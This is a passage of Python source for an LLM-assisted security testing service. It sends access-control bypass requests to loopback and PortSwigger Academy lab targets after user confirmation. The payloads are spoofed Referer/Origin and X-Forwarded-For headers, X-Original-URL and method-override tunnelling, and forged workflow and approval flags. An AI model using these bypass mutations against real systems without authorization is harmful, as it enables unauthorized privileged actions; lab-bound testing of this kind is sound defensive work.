"""Bounded active confirmation and replay for Context-Dependent Access Control loopback & Academy labs."""

from __future__ import annotations

import json
import re
import threading
import time
from dataclasses import dataclass
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit
from uuid import uuid4

import httpx

from app.domain.interfaces.llm_client import LLMClientError
from app.domain.models.context_access_active import (
    ContextAccessActiveCandidate,
    ContextAccessActiveChange,
    ContextAccessActiveConfirmResponse,
    ContextAccessActiveEvidence,
    ContextAccessActivePlanResponse,
    ContextAccessActiveRequestEvidence,
    ContextAccessActiveResponseEvidence,
    ContextAccessActiveRunResponse,
    ContextAccessActiveRunResult,
    ContextAccessActiveSource,
    ContextAccessMutation,
    ContextAccessVariant,
)
from app.domain.models.http_transaction import HttpTransaction
from app.infrastructure.llm.ollama_client import OllamaOutputLimitError
from app.rag.auth_active_output import AuthActiveDecision, AuthActiveOutputError
from app.rag.context_access_active_prompt import (
    build_context_access_active_prompt,
    parse_context_access_active_output,
)
from app.rag.context_access_query import (
    build_context_access_observation,
    extract_context_access_signals,
)
from app.rag.logic_notes import LogicIndexError
from app.services.active_http_transport import active_http_client, copy_request_headers
from app.services.active_plan_alignment import align_with_analysis
from app.services.authorization_target_policy import is_loopback_or_academy
from app.services.http_normalizer import header_entries, media_type

_ADMIN_PATH_MARKERS = ("admin", "admin-roles", "delete", "upgrade", "downgrade")
_MAX_PLANS = 256
_MAX_RUNS = 256
_SENSITIVE = ("password", "client_secret", "secret", "authorization", "cookie", "token")
_BUG_LOGIC_IDS = {
    "context_workflow_step_skip": ("LOGIC-CTX-001", "LOGIC-CTX-002", "LOGIC-CTX-003"),
    "context_state_transition_bypass": (
        "LOGIC-CTX-004",
        "LOGIC-CTX-005",
        "LOGIC-CTX-006",
    ),
    "context_referer_origin_trust": ("LOGIC-CTX-007", "LOGIC-CTX-008", "LOGIC-CTX-009"),
    "context_route_or_method_override": (
        "LOGIC-CTX-010",
        "LOGIC-CTX-011",
        "LOGIC-CTX-012",
    ),
    "context_client_attribute_trust": (
        "LOGIC-CTX-013",
        "LOGIC-CTX-014",
        "LOGIC-CTX-015",
    ),
}
_RISK_MAP = {
    "context_workflow_step_skip": {
        "severity": "high",
        "cwe": "CWE-841",
        "cvss_score": 7.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
    },
    "context_state_transition_bypass": {
        "severity": "high",
        "cwe": "CWE-840",
        "cvss_score": 7.1,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L",
    },
    "context_referer_origin_trust": {
        "severity": "medium",
        "cwe": "CWE-290",
        "cvss_score": 6.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N",
    },
    "context_route_or_method_override": {
        "severity": "high",
        "cwe": "CWE-285",
        "cvss_score": 7.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
    },
    "context_client_attribute_trust": {
        "severity": "high",
        "cwe": "CWE-472",
        "cvss_score": 7.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
    },
}


class ContextAccessActiveError(Exception):
    def __init__(self, code: str, message: str):
        self.code = code
        super().__init__(message)


@dataclass(frozen=True)
class _VariantRecord:
    variant_id: str
    label: str
    method: str
    url: str
    headers: tuple[tuple[str, str], ...]
    body: str
    body_preview: str
    content_type: str
    mutations: list[ContextAccessMutation]
    expected_signal: str


@dataclass(frozen=True)
class _PlanRecord:
    plan_id: str
    transaction: HttpTransaction
    candidate: ContextAccessActiveCandidate
    variants: tuple[_VariantRecord, ...]
    selected_variant_ids: tuple[str, ...]
    expires_at: float


class ContextAccessActiveService:
    def __init__(
        self,
        *,
        sender: httpx.Client | None = None,
        timeout_seconds: float = 5.0,
        plan_ttl_seconds: int = 600,
        retrieval=None,
        llm_client=None,
        llm_client_factory=None,
        planner=None,
    ):
        self._sender = sender
        self.timeout_seconds = timeout_seconds
        self.plan_ttl_seconds = plan_ttl_seconds
        self._retrieval = retrieval
        self._model = llm_client
        self._llm_client_factory = llm_client_factory
        self._planner = planner
        self._plans: dict[str, dict[str, _PlanRecord]] = {}
        self._runs: dict[str, ContextAccessActiveRunResponse] = {}
        self._run_variants: dict[str, tuple[_PlanRecord, _VariantRecord]] = {}
        self._lock = threading.RLock()

    def create_plan(
        self,
        transaction: HttpTransaction,
        hypothesis_types: list[str],
    ) -> ContextAccessActivePlanResponse:
        self._validate_target(transaction)
        candidates = self._candidates(transaction, set(hypothesis_types))
        if not candidates:
            raise ContextAccessActiveError(
                "CONTEXT_ACCESS_ACTIVE_NO_CANDIDATE",
                "No context-dependent access control mutation candidate is available for this request.",
            )
        (
            ordered,
            selected_candidate_id,
            selected_variant_ids,
            used_logic_ids,
            hypothesis,
            decision_reason,
            sources,
        ) = self._decide(transaction, candidates)
        ordered, selected_candidate_id, selected_variant_ids, decision_reason = (
            align_with_analysis(
                ordered,
                selected_candidate_id,
                selected_variant_ids,
                decision_reason,
                hypothesis_types,
            )
        )
        plan_id = str(uuid4())
        now = time.time()
        with self._lock:
            self._expire_plans_locked(now)
            self._plans[plan_id] = {
                candidate.candidate_id: _PlanRecord(
                    plan_id=plan_id,
                    transaction=transaction,
                    candidate=candidate,
                    variants=tuple(variants),
                    selected_variant_ids=tuple(
                        selected_variant_ids
                        if candidate.candidate_id == selected_candidate_id
                        else [variant.variant_id for variant in variants]
                    ),
                    expires_at=now + self.plan_ttl_seconds,
                )
                for candidate, variants in ordered
            }
            if len(self._plans) > _MAX_PLANS:
                oldest = list(self._plans)[: len(self._plans) - _MAX_PLANS]
                for key in oldest:
                    self._plans.pop(key, None)
        return ContextAccessActivePlanResponse(
            plan_id=plan_id,
            expires_in_seconds=self.plan_ttl_seconds,
            candidates=[candidate for candidate, _variants in ordered],
            selected_candidate_id=selected_candidate_id,
            selected_variant_ids=selected_variant_ids,
            used_logic_ids=used_logic_ids,
            hypothesis=hypothesis,
            decision_reason=decision_reason,
            retrieved_sources=sources,
            preview=(
                "Context-Dependent Access Control active testing sends bounded, allowlisted mutations "
                "to loopback lab and PortSwigger Academy targets only. Confirm Execution replays any winning variant."
            ),
        )

    def start_run(
        self,
        plan_id: str,
        candidate_id: str,
        user_confirmed: bool,
    ) -> ContextAccessActiveRunResponse:
        if not user_confirmed:
            raise ContextAccessActiveError(
                "CONTEXT_ACCESS_ACTIVE_CONFIRMATION_REQUIRED",
                "Context-Dependent Access Control active testing requires explicit confirmation.",
            )
        record = self._record(plan_id, candidate_id)
        run_id = str(uuid4())
        try:
            by_id = {variant.variant_id: variant for variant in record.variants}
            variants = [
                by_id[variant_id]
                for variant_id in record.selected_variant_ids
                if variant_id in by_id
            ] or list(record.variants)
            tested_variant_ids: list[str] = []
            evidence: list[ContextAccessActiveEvidence] = []
            winning_variant: _VariantRecord | None = None
            explanation = "No selected context-access mutation was executed."
            for variant in variants:
                variant_evidence, confirmed, candidate_explanation = (
                    self._execute_variant(record, variant)
                )
                tested_variant_ids.append(variant.variant_id)
                evidence.append(variant_evidence)
                explanation = candidate_explanation
                if confirmed:
                    winning_variant = variant
                    break
            risk = _RISK_MAP[record.candidate.bug_type]
            tested_mutations = [
                mutation
                for variant in record.variants
                if variant.variant_id in tested_variant_ids
                for mutation in variant.mutations
            ]
            result = ContextAccessActiveRunResult(
                final_classification=(
                    "confirmed_bypass"
                    if winning_variant is not None
                    else "not_confirmed"
                ),
                bug_type=record.candidate.bug_type,
                severity=risk["severity"],
                cwe=risk["cwe"],
                cvss_score=risk["cvss_score"],
                cvss_vector=risk["cvss_vector"],
                explanation=explanation,
                mutations=tested_mutations,
                evidence=evidence,
                tested_variant_ids=tested_variant_ids,
                winning_variant_id=(
                    winning_variant.variant_id if winning_variant is not None else None
                ),
                untested_variant_ids=[
                    variant.variant_id
                    for variant in record.variants
                    if variant.variant_id not in tested_variant_ids
                ],
                replanned_variant_ids=[],
            )
            run = ContextAccessActiveRunResponse(
                run_id=run_id,
                plan_id=plan_id,
                state="COMPLETED",
                selected_candidate=record.candidate,
                result=result,
            )
        except (ContextAccessActiveError, httpx.HTTPError, ValueError) as exc:
            run = ContextAccessActiveRunResponse(
                run_id=run_id,
                plan_id=plan_id,
                state="FAILED",
                selected_candidate=record.candidate,
                error=type(exc).__name__,
            )
        with self._lock:
            self._runs[run_id] = run
            selected_variant = next(
                (
                    variant
                    for variant in record.variants
                    if run.result is not None
                    and variant.variant_id == run.result.winning_variant_id
                ),
                record.variants[0],
            )
            self._run_variants[run_id] = (record, selected_variant)
            if len(self._runs) > _MAX_RUNS:
                oldest = list(self._runs)[: len(self._runs) - _MAX_RUNS]
                for key in oldest:
                    self._runs.pop(key, None)
                    self._run_variants.pop(key, None)
        return run

    def get_run(self, run_id: str) -> ContextAccessActiveRunResponse:
        with self._lock:
            run = self._runs.get(run_id)
        if run is None:
            raise ContextAccessActiveError(
                "CONTEXT_ACCESS_ACTIVE_RUN_NOT_FOUND",
                "Context-Dependent Access Control active run was not found.",
            )
        return run

    def confirm(self, run_id: str) -> ContextAccessActiveConfirmResponse:
        run = self.get_run(run_id)
        if run.state != "COMPLETED" or run.result is None:
            raise ContextAccessActiveError(
                "CONTEXT_ACCESS_ACTIVE_NOT_READY",
                "Context-Dependent Access Control active run has no completed result to confirm.",
            )
        with self._lock:
            replay = self._run_variants.get(run_id)
        if replay is None:
            raise ContextAccessActiveError(
                "CONTEXT_ACCESS_ACTIVE_RUN_NOT_FOUND",
                "Context-Dependent Access Control replay data was not found.",
            )
        record, variant = replay
        evidence, confirmed, explanation = self._execute_variant(record, variant)
        return ContextAccessActiveConfirmResponse(
            run_id=run_id,
            confirmed=confirmed,
            classification="confirmed_bypass" if confirmed else "not_confirmed",
            bug_type=run.result.bug_type,
            severity=run.result.severity,
            cwe=run.result.cwe,
            cvss_score=run.result.cvss_score,
            cvss_vector=run.result.cvss_vector,
            mutations=variant.mutations,
            evidence=[evidence],
            run_evidence=run.result.evidence,
            explanation=explanation,
        )

    def _decide(self, transaction: HttpTransaction, candidates):
        observation = build_context_access_observation(transaction)
        try:
            hits = (
                self._retrieval.retrieve(transaction)
                if self._retrieval is not None
                else []
            )
        except LogicIndexError as exc:
            raise ContextAccessActiveError(
                "CONTEXT_ACCESS_INDEX_NOT_READY",
                "Context-Dependent Access Control knowledge index is not ready for active planning.",
            ) from exc
        candidate_models = [item[0] for item in candidates]
        if self._planner is not None:
            planned = self._planner(observation, hits, candidate_models)
            if isinstance(planned, AuthActiveDecision):
                decision = planned
            else:
                candidate_id, reason = planned
                selected = next(
                    item
                    for item in candidate_models
                    if item.candidate_id == candidate_id
                )
                decision = AuthActiveDecision(
                    candidate_id=candidate_id,
                    variant_ids=[item.variant_id for item in selected.variants][:3],
                    used_logic_ids=[
                        item.logic_id
                        for item in hits
                        if item.logic_id in selected.source_logic_ids
                    ][:3]
                    or ([hits[0].logic_id] if hits else []),
                    hypothesis=selected.hypothesis or reason,
                    reason=reason,
                )
        else:
            prompt, schema = build_context_access_active_prompt(
                observation, hits, candidate_models
            )
            try:
                generated = self._client().generate_structured(prompt, schema)
            except OllamaOutputLimitError as exc:
                raise ContextAccessActiveError(
                    "CONTEXT_ACCESS_ACTIVE_MODEL_OUTPUT_LIMIT",
                    "Active planner reached the model output limit.",
                ) from exc
            except LLMClientError as exc:
                raise ContextAccessActiveError(
                    "CONTEXT_ACCESS_ACTIVE_MODEL_UNAVAILABLE",
                    "Active planner model is unavailable.",
                ) from exc
            try:
                decision = parse_context_access_active_output(
                    generated.text,
                    {candidate.candidate_id for candidate in candidate_models},
                    {
                        candidate.candidate_id: {
                            variant.variant_id for variant in candidate.variants
                        }
                        for candidate in candidate_models
                    },
                    {hit.logic_id for hit in hits},
                )
            except AuthActiveOutputError as exc:
                raise ContextAccessActiveError(
                    "CONTEXT_ACCESS_ACTIVE_MODEL_OUTPUT",
                    f"Active planner returned an invalid decision ({exc.code}).",
                ) from exc
        selected = [
            item for item in candidates if item[0].candidate_id == decision.candidate_id
        ]
        if not selected:
            raise ContextAccessActiveError(
                "CONTEXT_ACCESS_ACTIVE_CANDIDATE_NOT_FOUND",
                "Active planner selected an unknown candidate.",
            )
        ordered = selected + [item for item in candidates if item not in selected]
        sources = [
            ContextAccessActiveSource(
                logic_id=hit.logic_id,
                category=hit.category,
                source_url=hit.source_url,
                score=hit.score,
                mechanism=hit.text,
            )
            for hit in hits
        ]
        return (
            ordered,
            decision.candidate_id,
            decision.variant_ids,
            decision.used_logic_ids,
            decision.hypothesis,
            decision.reason,
            sources,
        )

    def _client(self):
        if self._model is None:
            if self._llm_client_factory is None:
                raise ContextAccessActiveError(
                    "CONTEXT_ACCESS_ACTIVE_MODEL_UNAVAILABLE",
                    "Active planner model is unavailable.",
                )
            try:
                self._model = self._llm_client_factory()
            except Exception as exc:
                raise ContextAccessActiveError(
                    "CONTEXT_ACCESS_ACTIVE_MODEL_UNAVAILABLE",
                    "Active planner model is unavailable.",
                ) from exc
        return self._model

    def _execute_variant(
        self, record: _PlanRecord, variant: _VariantRecord
    ) -> tuple[ContextAccessActiveEvidence, bool, str]:
        orig_req = record.transaction.request
        base_resp = self._send_http(
            orig_req.method,
            orig_req.url,
            copy_request_headers(orig_req),
            orig_req.body or "",
        )
        mutated_resp = self._send_http(
            variant.method,
            variant.url,
            list(variant.headers),
            variant.body,
        )
        confirmed, signals, explanation = _evaluate_response(
            record.candidate.bug_type,
            base_resp,
            mutated_resp,
        )
        changes = [
            ContextAccessActiveChange(
                target="request",
                operation="changed" if mut.operation != "remove" else "removed",
                location=", ".join(mut.fields) or "request",
                before=None,
                after=mut.value_preview,
                description=mut.description,
            )
            for mut in variant.mutations
        ]
        evidence = ContextAccessActiveEvidence(
            description=(
                f"Applied variant '{variant.variant_id}' ({variant.label}): "
                + (
                    "bypass signal observed."
                    if confirmed
                    else "mutation was rejected or no bypass signal observed."
                )
            ),
            original_request=_request_evidence(
                orig_req.method,
                orig_req.url,
                copy_request_headers(orig_req),
                orig_req.body or "",
            ),
            original_response=_response_evidence(base_resp),
            request=_request_evidence(
                variant.method, variant.url, list(variant.headers), variant.body
            ),
            response=_response_evidence(mutated_resp),
            changes=changes,
            observed_signals=signals,
        )
        return evidence, confirmed, explanation

    def _send_http(
        self,
        method: str,
        url: str,
        headers: list[tuple[str, str]],
        body: str,
    ) -> httpx.Response:
        if self._sender is not None:
            return self._sender.request(
                method.upper(), url, headers=headers, content=body
            )
        with active_http_client(self.timeout_seconds) as client:
            return client.request(method.upper(), url, headers=headers, content=body)

    def _candidates(
        self, transaction: HttpTransaction, hypothesis_types: set[str]
    ) -> list[tuple[ContextAccessActiveCandidate, list[_VariantRecord]]]:
        signals = extract_context_access_signals(transaction)
        path_lower = (urlsplit(transaction.request.url).path or "/").lower()
        is_admin_or_priv_path = any(
            marker in path_lower for marker in _ADMIN_PATH_MARKERS
        )
        built: list[tuple[ContextAccessActiveCandidate, list[_VariantRecord]]] = []

        if signals.workflow_segments or signals.workflow_params:
            built.append(self._workflow_candidate(transaction, signals))
        if signals.state_params or any(
            seg in signals.workflow_segments
            for seg in ("approve", "cancel", "refund", "unlock", "ship", "complete")
        ):
            built.append(self._state_transition_candidate(transaction, signals))
        if (
            signals.provenance_headers
            or is_admin_or_priv_path
            or any(
                seg in signals.workflow_segments
                for seg in ("export", "internal", "approve", "transfer", "confirm")
            )
        ):
            built.append(self._referer_origin_candidate(transaction))
        if (
            signals.override_headers
            or signals.workflow_segments
            or is_admin_or_priv_path
        ):
            built.append(self._route_method_candidate(transaction))
        if signals.client_attr_params or media_type(
            header_entries(transaction.request)
        ) in {"application/json", "application/x-www-form-urlencoded"}:
            built.append(self._client_attr_candidate(transaction, signals))

        if hypothesis_types:
            preferred = [item for item in built if item[0].bug_type in hypothesis_types]
            if preferred:
                others = [
                    item for item in built if item[0].bug_type not in hypothesis_types
                ]
                return preferred + others
        return built

    def _workflow_candidate(self, transaction: HttpTransaction, signals):
        bug_type = "context_workflow_step_skip"
        logic_ids = list(_BUG_LOGIC_IDS[bug_type])
        specs = [
            (
                f"{bug_type}-1-v1",
                "set workflow step=3 and stage=final",
                {"step": 3, "stage": "final"},
                "Set workflow step=3 and stage=final to skip verification step",
            ),
            (
                f"{bug_type}-1-v2",
                "set step=complete and verified=true",
                {"step": "complete", "verified": True},
                "Advance step to complete with verified=true",
            ),
        ]
        return self._build_payload_candidate(
            transaction,
            bug_type=bug_type,
            label="Multi-step workflow skip",
            reason="Multi-step workflow stages or step/stage parameters observed.",
            hypothesis="Final workflow step may accept client-advanced step or stage without server state validation.",
            expected_signal="200 OK completion/confirmation without prior verification step.",
            logic_ids=logic_ids,
            specs=specs,
            hint_fields=list(signals.workflow_params) or ["step", "stage"],
        )

    def _state_transition_candidate(self, transaction: HttpTransaction, signals):
        bug_type = "context_state_transition_bypass"
        logic_ids = list(_BUG_LOGIC_IDS[bug_type])
        specs = [
            (
                f"{bug_type}-1-v1",
                "set state=pending and status=approved",
                {"state": "pending", "status": "approved"},
                "Force eligible state='pending' and status='approved'",
            ),
            (
                f"{bug_type}-1-v2",
                "set status=completed and action=finalize",
                {"status": "completed", "action": "finalize"},
                "Force direct transition status='completed' with action='finalize'",
            ),
        ]
        return self._build_payload_candidate(
            transaction,
            bug_type=bug_type,
            label="State transition bypass",
            reason="Lifecycle action or state/status parameter observed.",
            hypothesis="Handler may trust client state/status values or fail to check current object lifecycle.",
            expected_signal="200 OK transition response on locked/ineligible resource.",
            logic_ids=logic_ids,
            specs=specs,
            hint_fields=list(signals.state_params) or ["state", "status", "action"],
        )

    def _referer_origin_candidate(self, transaction: HttpTransaction):
        bug_type = "context_referer_origin_trust"
        logic_ids = list(_BUG_LOGIC_IDS[bug_type])
        req = transaction.request
        split = urlsplit(req.url)
        origin = f"{split.scheme}://{split.netloc}"
        headers_base = copy_request_headers(req)

        variants: list[_VariantRecord] = []
        variant_models: list[ContextAccessVariant] = []
        header_specs = [
            (
                f"{bug_type}-1-v1",
                "spoof Referer: /admin and same-origin Origin",
                {"referer": f"{origin}/admin", "origin": origin},
                ["header.Referer", "header.Origin"],
                f"Referer={origin}/admin",
                "Spoof Referer and Origin headers to /admin console",
            ),
            (
                f"{bug_type}-1-v2",
                "spoof internal X-Forwarded-For / X-Real-IP 127.0.0.1",
                {
                    "x-forwarded-for": "127.0.0.1",
                    "x-real-ip": "127.0.0.1",
                    "x-client-ip": "127.0.0.1",
                },
                ["header.X-Forwarded-For", "header.X-Real-IP"],
                "X-Forwarded-For=127.0.0.1",
                "Spoof loopback client IP provenance headers",
            ),
            (
                f"{bug_type}-1-v3",
                "spoof Referer: /admin-roles and same-origin Origin",
                {"referer": f"{origin}/admin-roles", "origin": origin},
                ["header.Referer", "header.Origin"],
                f"Referer={origin}/admin-roles",
                "Spoof Referer and Origin headers to /admin-roles console",
            ),
        ]
        for variant_id, label, hdr_updates, fields, preview_val, desc in header_specs:
            next_headers = _replace_headers(headers_base, hdr_updates)
            mut = ContextAccessMutation(
                variant_id=variant_id,
                operation="set",
                fields=fields,
                value_preview=preview_val,
                description=desc,
                logic_ids=logic_ids[:2],
            )
            ct = media_type(header_entries(req)) or "application/json"
            variants.append(
                _VariantRecord(
                    variant_id=variant_id,
                    label=label,
                    method=req.method.upper(),
                    url=req.url,
                    headers=tuple(next_headers),
                    body=req.body or "",
                    body_preview=preview_val,
                    content_type=ct,
                    mutations=[mut],
                    expected_signal="200 OK accepted with spoofed provenance header.",
                )
            )
            variant_models.append(
                ContextAccessVariant(
                    variant_id=variant_id,
                    label=label,
                    mutations=[mut],
                    body_preview=preview_val,
                    content_type=ct,
                    expected_signal="200 OK accepted with spoofed provenance header.",
                )
            )
        cand = ContextAccessActiveCandidate(
            candidate_id=f"{bug_type}-1",
            bug_type=bug_type,
            label="Referer / Origin / IP provenance trust",
            reason="Contextual provenance headers or protected action path detected.",
            mutations=[v.mutations[0] for v in variants],
            variants=variant_models,
            body_preview=variants[0].body_preview,
            expected_signal="200 OK with spoofed Referer/Origin/X-Forwarded-For.",
            source_logic_ids=logic_ids,
            hypothesis="Access check may trust client-controlled Referer, Origin, or X-Forwarded-For headers.",
        )
        return cand, variants

    def _route_method_candidate(self, transaction: HttpTransaction):
        bug_type = "context_route_or_method_override"
        logic_ids = list(_BUG_LOGIC_IDS[bug_type])
        req = transaction.request
        split = urlsplit(req.url)
        orig_path = split.path or "/"
        root_url = urlunsplit((split.scheme, split.netloc, "/", split.query, ""))
        public_url = urlunsplit(
            (split.scheme, split.netloc, "/public/info", split.query, "")
        )
        alt_method = "GET" if req.method.upper() == "POST" else "POST"
        headers_base = copy_request_headers(req)

        variants: list[_VariantRecord] = []
        variant_models: list[ContextAccessVariant] = []
        specs = [
            (
                f"{bug_type}-1-v1",
                f"X-Original-URL / X-Rewrite-URL -> {orig_path} on /public/info",
                "GET",
                public_url,
                _replace_headers(
                    headers_base,
                    {"x-original-url": orig_path, "x-rewrite-url": orig_path},
                ),
                "",
                ["header.X-Original-URL", "url.path"],
                f"X-Original-URL={orig_path}",
                f"Tunnel restricted path {orig_path} via X-Original-URL on public route",
            ),
            (
                f"{bug_type}-1-v2",
                f"switch HTTP method {req.method.upper()} -> {alt_method}",
                alt_method,
                req.url,
                _replace_headers(
                    headers_base,
                    {"x-http-method-override": alt_method},
                ),
                "" if alt_method == "GET" else (req.body or "{}"),
                ["request.method", "header.X-HTTP-Method-Override"],
                f"{alt_method} + override",
                f"Send {alt_method} with X-HTTP-Method-Override to bypass verb-scoped filter",
            ),
            (
                f"{bug_type}-1-v3",
                f"X-Original-URL / X-Rewrite-URL -> {orig_path} on root /",
                "GET",
                root_url,
                _replace_headers(
                    headers_base,
                    {"x-original-url": orig_path, "x-rewrite-url": orig_path},
                ),
                "",
                ["header.X-Original-URL", "url.path"],
                f"GET / + X-Original-URL={orig_path}",
                f"Tunnel restricted path {orig_path} via X-Original-URL on root path /",
            ),
        ]
        for (
            variant_id,
            label,
            method,
            url,
            hdrs,
            body,
            fields,
            preview_val,
            desc,
        ) in specs:
            mut = ContextAccessMutation(
                variant_id=variant_id,
                operation="set",
                fields=fields,
                value_preview=preview_val,
                description=desc,
                logic_ids=logic_ids[:2],
            )
            ct = media_type(header_entries(req)) or "application/json"
            variants.append(
                _VariantRecord(
                    variant_id=variant_id,
                    label=label,
                    method=method,
                    url=url,
                    headers=tuple(hdrs),
                    body=body,
                    body_preview=preview_val,
                    content_type=ct,
                    mutations=[mut],
                    expected_signal="200 OK accepted under route or method override.",
                )
            )
            variant_models.append(
                ContextAccessVariant(
                    variant_id=variant_id,
                    label=label,
                    mutations=[mut],
                    body_preview=preview_val,
                    content_type=ct,
                    expected_signal="200 OK accepted under route or method override.",
                )
            )
        cand = ContextAccessActiveCandidate(
            candidate_id=f"{bug_type}-1",
            bug_type=bug_type,
            label="Route / HTTP method override bypass",
            reason="Contextual route or HTTP method enforcement target detected.",
            mutations=[v.mutations[0] for v in variants],
            variants=variant_models,
            body_preview=variants[0].body_preview,
            expected_signal="200 OK when X-Original-URL or alternate HTTP method is supplied.",
            source_logic_ids=logic_ids,
            hypothesis="Access policy may check outer URL or HTTP verb while downstream dispatches override headers.",
        )
        return cand, variants

    def _client_attr_candidate(self, transaction: HttpTransaction, signals):
        bug_type = "context_client_attribute_trust"
        logic_ids = list(_BUG_LOGIC_IDS[bug_type])
        specs = [
            (
                f"{bug_type}-1-v1",
                "set verified=true, approved=true",
                {"verified": True, "approved": True, "is_verified": True},
                "Set client context flags verified=true, approved=true",
            ),
            (
                f"{bug_type}-1-v2",
                "set tier=enterprise, fee_waived=true, bypass=true",
                {"tier": "enterprise", "fee_waived": True, "bypass": True},
                "Set elevated client attributes tier=enterprise and bypass=true",
            ),
        ]
        return self._build_payload_candidate(
            transaction,
            bug_type=bug_type,
            label="Client-supplied context attribute trust",
            reason="Client-side context or approval attributes present.",
            hypothesis="Server may trust client-supplied verified/approved/tier flags instead of server-side context.",
            expected_signal="200 OK privileged action or elevated tier/approval in response.",
            logic_ids=logic_ids,
            specs=specs,
            hint_fields=list(signals.client_attr_params)
            or ["verified", "approved", "tier"],
        )

    def _build_payload_candidate(
        self,
        transaction: HttpTransaction,
        *,
        bug_type: str,
        label: str,
        reason: str,
        hypothesis: str,
        expected_signal: str,
        logic_ids: list[str],
        specs: list[tuple[str, str, dict[str, object], str]],
        hint_fields: list[str],
    ) -> tuple[ContextAccessActiveCandidate, list[_VariantRecord]]:
        req = transaction.request
        headers_base = copy_request_headers(req)
        ct = media_type(header_entries(req)) or "application/json"
        variants: list[_VariantRecord] = []
        variant_models: list[ContextAccessVariant] = []

        for variant_id, v_label, updates, desc in specs:
            next_url, next_body, next_headers, next_ct = _apply_payload_updates(
                req.url, req.body or "", headers_base, ct, updates
            )
            mut = ContextAccessMutation(
                variant_id=variant_id,
                operation="set",
                fields=hint_fields[:3],
                value_preview=", ".join(
                    f"{k}={v}" for k, v in list(updates.items())[:3]
                ),
                description=desc,
                logic_ids=logic_ids[:2],
            )
            variants.append(
                _VariantRecord(
                    variant_id=variant_id,
                    label=v_label,
                    method=req.method.upper(),
                    url=next_url,
                    headers=tuple(next_headers),
                    body=next_body,
                    body_preview=(next_body or next_url)[:140],
                    content_type=next_ct,
                    mutations=[mut],
                    expected_signal=expected_signal,
                )
            )
            variant_models.append(
                ContextAccessVariant(
                    variant_id=variant_id,
                    label=v_label,
                    mutations=[mut],
                    body_preview=(next_body or next_url)[:140],
                    content_type=next_ct,
                    expected_signal=expected_signal,
                )
            )
        cand = ContextAccessActiveCandidate(
            candidate_id=f"{bug_type}-1",
            bug_type=bug_type,
            label=label,
            reason=reason,
            mutations=[v.mutations[0] for v in variants],
            variants=variant_models,
            body_preview=variants[0].body_preview,
            expected_signal=expected_signal,
            source_logic_ids=logic_ids,
            hypothesis=hypothesis,
        )
        return cand, variants

    def _validate_target(self, transaction: HttpTransaction) -> None:
        if not is_loopback_or_academy(transaction.request.url):
            raise ContextAccessActiveError(
                "CONTEXT_ACCESS_ACTIVE_LOCAL_ONLY",
                "Context-Dependent Access Control active testing supports loopback lab and PortSwigger Academy targets only.",
            )

    def _expire_plans_locked(self, now: float) -> None:
        expired = [
            plan_id
            for plan_id, records in self._plans.items()
            if any(item.expires_at < now for item in records.values())
        ]
        for key in expired:
            self._plans.pop(key, None)

    def _record(self, plan_id: str, candidate_id: str) -> _PlanRecord:
        now = time.time()
        with self._lock:
            self._expire_plans_locked(now)
            records = self._plans.get(plan_id)
            if records is None:
                raise ContextAccessActiveError(
                    "CONTEXT_ACCESS_ACTIVE_PLAN_NOT_FOUND",
                    "Context-Dependent Access Control active plan was not found or expired.",
                )
            record = records.get(candidate_id)
            if record is None:
                raise ContextAccessActiveError(
                    "CONTEXT_ACCESS_ACTIVE_CANDIDATE_NOT_FOUND",
                    "Selected Context-Dependent Access Control candidate was not found in the plan.",
                )
            if record.expires_at < now:
                self._plans.pop(plan_id, None)
                raise ContextAccessActiveError(
                    "CONTEXT_ACCESS_ACTIVE_PLAN_EXPIRED",
                    "Context-Dependent Access Control active plan has expired.",
                )
            return record


def _apply_payload_updates(
    url: str,
    body: str,
    headers: list[tuple[str, str]],
    ct: str,
    updates: dict[str, object],
) -> tuple[str, str, list[tuple[str, str]], str]:
    stripped = body.strip()
    if stripped.startswith("{") or ct == "application/json":
        try:
            obj = json.loads(stripped) if stripped else {}
        except json.JSONDecodeError:
            obj = {}
        if not isinstance(obj, dict):
            obj = {}
        merged = dict(obj)
        merged.update(updates)
        next_body = json.dumps(merged, separators=(",", ":"))
        return (
            url,
            next_body,
            _replace_headers(headers, {"content-type": "application/json"}),
            "application/json",
        )

    if "=" in stripped or ct == "application/x-www-form-urlencoded":
        pairs = parse_qsl(stripped, keep_blank_values=True)
        merged = {k: v for k, v in pairs}
        for key, val in updates.items():
            merged[key] = str(val).lower() if isinstance(val, bool) else str(val)
        next_body = urlencode(list(merged.items()))
        return (
            url,
            next_body,
            _replace_headers(
                headers, {"content-type": "application/x-www-form-urlencoded"}
            ),
            "application/x-www-form-urlencoded",
        )

    split = urlsplit(url)
    q_pairs = dict(parse_qsl(split.query, keep_blank_values=True))
    for key, val in updates.items():
        q_pairs[key] = str(val).lower() if isinstance(val, bool) else str(val)
    next_url = urlunsplit(
        (split.scheme, split.netloc, split.path, urlencode(list(q_pairs.items())), "")
    )
    return next_url, body, list(headers), ct


def _replace_headers(
    headers: list[tuple[str, str]], updates: dict[str, str]
) -> list[tuple[str, str]]:
    lower_keys = {k.lower() for k in updates}
    kept = [(k, v) for k, v in headers if k.lower() not in lower_keys]
    for key, val in updates.items():
        kept.append((key, val))
    return kept


def _is_error_response(response: httpx.Response) -> bool:
    if response.status_code >= 400:
        return True
    try:
        data = response.json()
    except ValueError:
        data = None
    if isinstance(data, dict):
        if data.get("status") == "error" or data.get("error"):
            return True
    lowered = response.text.lower()
    return any(
        marker in lowered
        for marker in (
            "admin interface only available",
            "invalid referer",
            "missing parameter",
            "unauthorized access",
            "access denied",
        )
    )


def _looks_authenticated_success(text: str) -> bool:
    return bool(
        re.search(
            r'"status"\s*:\s*"(?:success|ok|approved|completed|confirmed)"'
            r'|"approved"\s*:\s*true|"completed"\s*:\s*true|"bypassed"\s*:\s*true'
            r"|admin panel|congratulations, you solved|/admin/delete|user deleted|downgraded|upgraded|role changed",
            text,
            re.I,
        )
    )


def _evaluate_response(
    bug_type: str,
    baseline: httpx.Response,
    mutated: httpx.Response,
) -> tuple[bool, list[str], str]:
    signals: list[str] = [
        f"baseline_status={baseline.status_code}",
